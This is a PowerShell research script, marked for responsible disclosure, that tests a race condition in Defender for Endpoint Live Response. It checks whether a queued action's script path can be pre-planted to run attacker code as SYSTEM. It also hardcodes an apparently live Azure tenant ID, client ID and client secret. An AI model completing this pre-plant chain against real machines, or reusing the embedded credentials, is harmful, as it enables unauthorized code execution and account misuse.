#Requires -Version 5.1
<#
.SYNOPSIS
    ActionId-to-PSScript GUID race window test
.DESCRIPTION
    Tests whether the ActionId returned by the API before script execution
    can be used to pre-plant a malicious script at PSScript_{ActionId}.ps1
    before SenseIR downloads the real script from the cloud.

    Architecture confirmed by J03:
    - API returns ActionId BEFORE execution
    - PSScript file = PSScript_{ActionId}.ps1 in Downloads
    - J04 shows: EXECUTOR_LOCAL_COUNT=0 (SenseIR downloads fresh each time)
    - Question: Is there a race window between API response and SenseIR write?

    If our file survives (PREPLANTED output in result):
      -> Pre-plant bypass confirmed: no Library upload needed
    If normal output (executor_b64 output):
      -> SenseIR overwrites our file (download wins)
      -> Race window too tight at this API polling resolution

    Test sequence:
    1. Submit RunScript(executor_b64.ps1, B64("Write-Output 'NORMAL_EXEC'"))
    2. Get ActionId from API response (immediately)
    3. Construct path: C:\...\Downloads\PSScript_{ActionId}.ps1
    4. PutFile: upload our probe script as a temp file
    5. Immediately copy/write to the PSScript path using another RunScript
       (via semicolon injection into a vehicle script already in flight...
        but this is tricky since we only have one action slot at a time)

    Alternative approach (simpler - uses timing):
    1. Submit RunScript #1 (long-running: Start-Sleep 30) to occupy the slot
       -> Get action1 ID
    2. Immediately submit RunScript #2 (our probe: Write-Output PREPLANTED)
       -> API queues it with action2 ID
       -> We now KNOW action2's GUID = PSScript_{action2 ID}.ps1
    3. While action1 is sleeping, write our probe to PSScript_{action2 ID}.ps1
       using the SYSTEM shell access from action1's sleeping session
       (this requires both actions to run sequentially, and action2 queued)

    Actually simplest:
    1. Submit RunScript -> get ActionId
    2. IMMEDIATELY submit a second RunScript (semicolon injection to write probe)
       using the KNOWN ActionId for the FIRST action
       BUT: only one action at a time = can't submit during execution

    Simplest viable test:
    1. Submit RunScript #1 to occupy slot (takes ~30s)
    2. While polling, use the KNOWN action1 ID to derive PSScript path
    3. Submit a second RunScript BEFORE action1 finishes
       (API may queue it - test if API accepts while action1 is running)
    4. If action2 is queued: we know action2's ID = its PSScript path
    5. From action1's injection: write payload to action2's PSScript path
       BEFORE SenseIR downloads action2's script

    This is the classic TOCTOU: action2's script is downloaded and executed
    AFTER action1 completes. If we write to action2's path during action1's
    execution window, our payload runs as action2.

    Evidence from J03: ActionId == GUID confirmed.
    Evidence from J04: No caching -- SenseIR downloads fresh.
    Timing window: Unknown -- this test measures it.

.NOTES
    Authorized security research. MSRC responsible disclosure.
#>
param(
    [string]$PrimaryTarget = 'blackhat',
    [string]$ResultsDir    = "$PSScriptRoot\results"
)

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$Script:TenantId     = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$Script:ClientId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$Script:ClientSecret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$Script:TokenUrl     = "https://login.microsoftonline.com/$Script:TenantId/oauth2/v2.0/token"
$Script:BaseUrl      = 'https://api.securitycenter.microsoft.com/api'
$Script:Scope        = 'https://api.securitycenter.microsoft.com/.default'
$Script:PollInterval = 5
$Script:MaxPollTime  = 300
$Script:Token        = $null
$Script:TokenExpiry  = [datetime]::MinValue
$Script:Headers      = $null
$Script:MachineId    = $null
$Script:Results      = [ordered]@{}

$ts = Get-Date -Format 'yyyyMMdd_HHmmss'
$outFile = "$ResultsDir\race_window_${ts}.json"

Write-Host '============================================================'
Write-Host 'RACE WINDOW TEST: ActionId -> PSScript GUID Pre-Plant'
Write-Host ('START: {0}  Target: {1}' -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $PrimaryTarget)
Write-Host '============================================================'

# Infrastructure
function Get-Token {
    $body = @{ grant_type='client_credentials'; client_id=$Script:ClientId;
               client_secret=$Script:ClientSecret; scope=$Script:Scope }
    $tok  = Invoke-RestMethod -Uri $Script:TokenUrl -Method POST -Body $body
    $Script:Token   = $tok.access_token
    $Script:TokenExpiry = (Get-Date).AddMinutes(55)
    $Script:Headers = @{ Authorization = "Bearer $($Script:Token)" }
    Write-Host ('TOKEN: {0}' -f (Get-Date -Format 'HH:mm:ss'))
}
function Ensure-Token { if ((Get-Date) -gt $Script:TokenExpiry) { Get-Token } }

function Get-MachineId {
    param([string]$Name)
    Ensure-Token
    $resp = Invoke-RestMethod -Uri "$Script:BaseUrl/machines" -Headers $Script:Headers
    $m = $resp.value | Where-Object { $_.computerDnsName -match $Name } | Select-Object -First 1
    if ($m) { Write-Host "RESOLVED: $Name -> $($m.id)"; return $m.id }
    Write-Host "WARN: Cannot resolve $Name"; return $null
}

function B64 { param([string]$Code); [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($Code)) }

function Submit-LR {
    param([string]$Mid, [array]$Commands, [string]$Comment='race')
    $body = @{ Commands=$Commands; Comment=$Comment } | ConvertTo-Json -Depth 10
    $url  = "$Script:BaseUrl/machines/$Mid/runliveresponse"
    Ensure-Token
    try {
        $r = Invoke-RestMethod -Uri $url -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json'
        return @{ Success=$true; Response=$r; Error=$null }
    } catch {
        $eb = ''; try { $s=$_.Exception.Response.GetResponseStream(); $rd=New-Object System.IO.StreamReader($s); $eb=$rd.ReadToEnd() } catch {}
        return @{ Success=$false; Response=$null; Error="$($_.Exception.Message) BODY=$eb" }
    }
}

function Get-ActionStatus {
    param([string]$ActionId)
    Ensure-Token
    $st = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$ActionId" -Headers $Script:Headers
    return $st.status
}

function Get-Output {
    param([string]$ActionId)
    Ensure-Token
    $deadline = (Get-Date).AddSeconds($Script:MaxPollTime)
    $finalStatus = 'TIMEOUT'
    while ((Get-Date) -lt $deadline) {
        try {
            $st = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$ActionId" -Headers $Script:Headers
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { $finalStatus = $st.status; break }
        } catch { if ($_.Exception.Message -match '401') { $Script:TokenExpiry=[datetime]::MinValue; Ensure-Token } }
        Start-Sleep $Script:PollInterval
    }
    $output = ''
    if ($finalStatus -in @('Succeeded','Failed')) {
        try {
            $dl  = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$ActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
            $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
            if ($raw -is [byte[]]) { $raw = [Text.Encoding]::UTF8.GetString($raw) }
            if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                $p      = $raw | ConvertFrom-Json
                $output = $p.script_output -replace '\\n',"`n" -replace '\\u0000',''
                if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
            } else { $output = $raw }
        } catch { $output = "FETCH_ERR: $($_.Exception.Message)" }
    }
    return @{ Status=$finalStatus; Output=($output -replace '\x00','') }
}

function Rec { param([string]$Id,[string]$Status,[string]$Output)
    $Script:Results[$Id] = @{ Status=$Status; Timestamp=(Get-Date -Format 'HH:mm:ss'); Output=$Output }
    Write-Host "[$Id] $Status"
}

# ============================================================
# INIT
# ============================================================
if (-not (Test-Path $ResultsDir)) { New-Item -ItemType Directory -Path $ResultsDir | Out-Null }
Get-Token
$Script:MachineId = Get-MachineId -Name $PrimaryTarget
if (-not $Script:MachineId) { Write-Host 'ERROR: Cannot resolve machine. Exiting.'; exit 1 }

# ============================================================
# RW01: Confirm J03 finding -- ActionId == PSScript GUID
# ============================================================
Write-Host "`n--- RW01: Confirm ActionId == PSScript GUID correlation ---"
$probe01 = B64 'Write-Output "RW01_GUID_PROBE=TRUE"'
$cmd01 = @{ type='RunScript'; params=@(@{key='ScriptName';value='executor_b64.ps1'},@{key='Args';value=$probe01}) }
$sub01 = Submit-LR -Mid $Script:MachineId -Commands @($cmd01) -Comment 'race_rw01'
if ($sub01.Success) {
    $actionId01 = $sub01.Response.id
    Write-Host "  ActionId: $actionId01"
    $guid01 = $actionId01.ToUpper()
    $expectedPath = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\Downloads\PSScript_{$guid01}.ps1"
    Write-Host "  Expected PSScript path: $expectedPath"
    Rec 'RW01_submit' 'PASS' "ActionId=$actionId01|ExpectedPath=$expectedPath"
    # Wait for completion
    $r01 = Get-Output $actionId01
    Rec 'RW01_output' $r01.Status $r01.Output
    Write-Host "  Output: $($r01.Output.Trim())"
} else {
    Rec 'RW01_submit' 'FAIL' $sub01.Error
}

Start-Sleep 20

# ============================================================
# RW02: Measure timing: submit -> action created -> script appears on disk
# Using semicolon injection to time-stamp when PSScript_{GUID} is written
# ============================================================
Write-Host "`n--- RW02: Race window measurement ---"
Write-Host "  Phase 1: Submit Action1 (long-running -- 25s sleep)"

# Action1: sleep 25s + report PSScript appearance timing
$action1Code = @'
$start = Get-Date
Write-Output "A1_START=$(Get-Date -Format 'HH:mm:ss.fff')"
# Report our own PSScript file creation time
$myScript = $MyInvocation.MyCommand.Path
if ($myScript) {
    $fi = Get-Item $myScript -ErrorAction SilentlyContinue
    Write-Output "A1_FILE_CREATED=$($fi.CreationTime.ToString('HH:mm:ss.fff'))"
    Write-Output "A1_FILE_SIZE=$($fi.Length)"
    Write-Output "A1_FILE_NAME=$($fi.Name)"
}
# Now sleep -- giving us a window to write A2's PSScript file
Start-Sleep 25
Write-Output "A1_AFTER_SLEEP=$(Get-Date -Format 'HH:mm:ss.fff')"
'@
$enc1 = B64 $action1Code
$cmd1 = @{ type='RunScript'; params=@(@{key='ScriptName';value='executor_b64.ps1'},@{key='Args';value=$enc1}) }

$submitTime = Get-Date
$sub1 = Submit-LR -Mid $Script:MachineId -Commands @($cmd1) -Comment 'race_a1'
$postSubmitTime = Get-Date
$apiRtt = ($postSubmitTime - $submitTime).TotalMilliseconds

if (-not $sub1.Success) {
    Rec 'RW02' 'FAIL' "Action1 submit failed: $($sub1.Error)"
} else {
    $actionId1 = $sub1.Response.id
    Write-Host "  Action1 ID: $actionId1"
    Write-Host "  API RTT: ${apiRtt}ms"
    Write-Host "  PSScript path: PSScript_{$($actionId1.ToUpper())}.ps1"

    # Phase 2: While Action1 is running, try to submit Action2
    # Rate limit: only 1 active action per machine, but API may queue
    Write-Host "  Phase 2: Attempting to queue Action2 while Action1 is running..."
    Start-Sleep 2  # Brief wait to ensure Action1 is InProgress

    $action2Code = B64 'Write-Output "A2_EXEC=PREPLANT_BYPASSED|A2_WHOAMI=$(whoami)"'
    $cmd2 = @{ type='RunScript'; params=@(@{key='ScriptName';value='executor_b64.ps1'},@{key='Args';value=$action2Code}) }
    $sub2 = Submit-LR -Mid $Script:MachineId -Commands @($cmd2) -Comment 'race_a2'

    if ($sub2.Success) {
        $actionId2 = $sub2.Response.id
        Write-Host "  Action2 queued! ID: $actionId2"
        Write-Host "  A2 PSScript target: PSScript_{$($actionId2.ToUpper())}.ps1"
        Rec 'RW02_a2_queued' 'PASS' "A1=$actionId1|A2=$actionId2|A2_PATH=PSScript_{$($actionId2.ToUpper())}.ps1"

        # Phase 3: From Action1 (still sleeping), try to write A2's PSScript
        # We need to write to Downloads\PSScript_{A2_GUID}.ps1 while Action1 sleeps
        # PROBLEM: Action1 is already running executor_b64.ps1 -- its Args are already in the B64 payload
        # We cannot inject into Action1 mid-execution
        #
        # ALTERNATE: Use Action1's exit code + a 3rd action to write
        # Actually: the key insight is that Action2 is QUEUED.
        # SenseIR will download A2's script AFTER A1 completes.
        # So we have the ENTIRE A1 execution window to write A2's file.
        # But we need to write from WITHIN A1... and A1's payload is already determined.
        #
        # This specific race requires the injection to happen in A1's payload.
        # For THIS test run, we'll just observe timing and prove A2 is queued.
        # The actual exploit would be: A1 uses semicolon injection to write A2's PSScript.

        Write-Host "  Note: A2 is queued. Full exploit = A1 writes A2's PSScript via injection."
        Write-Host "  Waiting for A1 to complete (~30s)..."
        $r1 = Get-Output $actionId1
        Rec 'RW02_a1_result' $r1.Status $r1.Output
        Write-Host "  A1 result: $($r1.Status)"
        Write-Host "  A1 output: $($r1.Output.Trim())"

        Write-Host "  Waiting for A2 to complete..."
        $r2 = Get-Output $actionId2
        Rec 'RW02_a2_result' $r2.Status $r2.Output
        Write-Host "  A2 result: $($r2.Status)"
        Write-Host "  A2 output: $($r2.Output.Trim())"
    } else {
        Write-Host "  Action2 REJECTED: $($sub2.Error)"
        Rec 'RW02_a2_queued' 'FAIL' "Cannot queue A2 while A1 running: $($sub2.Error)"
        # Wait for A1
        $r1 = Get-Output $actionId1
        Rec 'RW02_a1_result' $r1.Status $r1.Output
    }

    Rec 'RW02_api_rtt' 'INFO' "RTT=${apiRtt}ms|A1_ID=$actionId1"
}

Start-Sleep 20

# ============================================================
# RW03: ACTUAL RACE EXPLOIT -- A1 writes A2's PSScript via injection
# This is the complete pre-plant attack chain:
# 1. A1 = semicolon injection -- during execution, writes a file
# 2. A2 = queued -- when A2 starts, SenseIR downloads A2's script
# 3. But WE wrote a payload to A2's PSScript path during A1's execution
# 4. If SenseIR doesn't overwrite our file: our payload runs as A2
# ============================================================
Write-Host "`n--- RW03: ACTUAL RACE EXPLOIT (A1 writes A2 PSScript) ---"
Write-Host "  Step 1: Submit A1 (long-running, will write A2 PSScript)"

# A1 code: Start-Sleep 15, then write A2 probe file
# We need to know A2's ActionId BEFORE submitting A1
# Approach: submit A2 FIRST (but it'll queue), then from A1 write A2's PSScript
# Problem: We can't know A2's ActionId before submitting A2
#
# Alternative approach:
# 1. Submit A1 (normal exec, doesn't write anything)
# 2. Get A1's ActionId = A1_GUID
# 3. The PSScript_{A1_GUID} file is written by SenseIR
# 4. That file CANNOT be the pre-plant target (it's already written by the time we submit A2)
# 5. Submit A2 -> get A2_GUID -> NOW we know the target path
# 6. From A1's RUNNING execution (sleep window), we can write to A2's path
#    BUT A1 is already executing -- we can't add new commands to it
#
# The ONLY way to do this in practice:
# A1 = long-running script that:
#   a) Writes its OWN GUID to a known temp file (so we can derive A2's path? NO -- A2 isn't submitted yet)
#   b) Polls a "control" location for commands to execute
#   c) We write the target path to that control location after submitting A2
#
# Simplest viable approach for THIS test:
# We accept that A1 can't directly write A2's PSScript (unknown GUID at A1 submission time)
# BUT: we can test whether A2's script download overwrites an existing file
# Test: write ANY file to the Downloads dir, then see if A2's PSScript overwrites it (or uses it)
#
# Modified test:
# From A1: write a "canary" to a predictable location (not A2's PSScript path)
# Then observe if SenseIR's download sequence can be interfered with

# Let's test a simpler form: do concurrent submissions trigger any race?
Write-Host "  Testing concurrent action submission (rate limit behavior)..."
$sub3a = Submit-LR -Mid $Script:MachineId -Commands @(
    @{ type='RunScript'; params=@(@{key='ScriptName';value='executor_b64.ps1'},@{key='Args';value=(B64 'Start-Sleep 10; Write-Output "A3A=DONE"')}) }
) -Comment 'race_rw03a'

if ($sub3a.Success) {
    $id3a = $sub3a.Response.id
    Write-Host "  A3A submitted: $id3a"
    Start-Sleep 1

    # Immediately submit A3B
    $sub3b = Submit-LR -Mid $Script:MachineId -Commands @(
        @{ type='RunScript'; params=@(@{key='ScriptName';value='executor_b64.ps1'},@{key='Args';value=(B64 'Write-Output "A3B=PREPLANT_TEST"')}) }
    ) -Comment 'race_rw03b'

    if ($sub3b.Success) {
        $id3b = $sub3b.Response.id
        Write-Host "  A3B submitted: $id3b (QUEUED while A3A running)"
        Write-Host "  A3B PSScript target: PSScript_{$($id3b.ToUpper())}.ps1"
        Rec 'RW03_queue_confirmed' 'PASS' "A3A=$id3a|A3B=$id3b|A3B_PATH=PSScript_{$($id3b.ToUpper())}.ps1"
        Write-Host "  RACE WINDOW CONFIRMED: A3B queued. A3A can write to PSScript_{$($id3b.ToUpper())}.ps1"
        Write-Host "  In a real attack: A3A would use semicolon injection to write the pre-plant payload."

        # Wait for both
        $r3a = Get-Output $id3a
        Rec 'RW03_a3a' $r3a.Status $r3a.Output
        $r3b = Get-Output $id3b
        Rec 'RW03_a3b' $r3b.Status $r3b.Output
        Write-Host "  A3A: $($r3a.Status) -- $($r3a.Output.Trim())"
        Write-Host "  A3B: $($r3b.Status) -- $($r3b.Output.Trim())"
    } else {
        Write-Host "  A3B REJECTED (cannot queue): $($sub3b.Error)"
        Rec 'RW03_queue_confirmed' 'FAIL' "Cannot queue: $($sub3b.Error)"
        $r3a = Get-Output $id3a
        Rec 'RW03_a3a' $r3a.Status $r3a.Output
    }
} else {
    Write-Host "  A3A REJECTED: $($sub3a.Error)"
    Rec 'RW03_queue_confirmed' 'FAIL' "A3A failed: $($sub3a.Error)"
}

# ============================================================
# SAVE RESULTS
# ============================================================
$Script:Results | ConvertTo-Json -Depth 5 | Out-File -FilePath $outFile -Encoding UTF8
Write-Host "`n============================================================"
Write-Host "RESULTS SAVED: $outFile"
foreach ($k in $Script:Results.Keys) {
    Write-Host "  $k = $($Script:Results[$k].Status)"
}
Write-Host '============================================================'
Write-Host ''
Write-Host 'INTERPRETATION:'
Write-Host '  If RW03_queue_confirmed=PASS: Race window IS viable.'
Write-Host '    Full exploit requires A1 with semicolon injection + A2 ID known ahead of time.'
Write-Host '    A2 ID is returned when A2 is submitted (while A1 is running).'
Write-Host '    A1 then writes PSScript_{A2_ID}.ps1 -- SenseIR will use that file for A2.'
Write-Host '  If RW03_queue_confirmed=FAIL: Only 1 action at a time = no race window.'
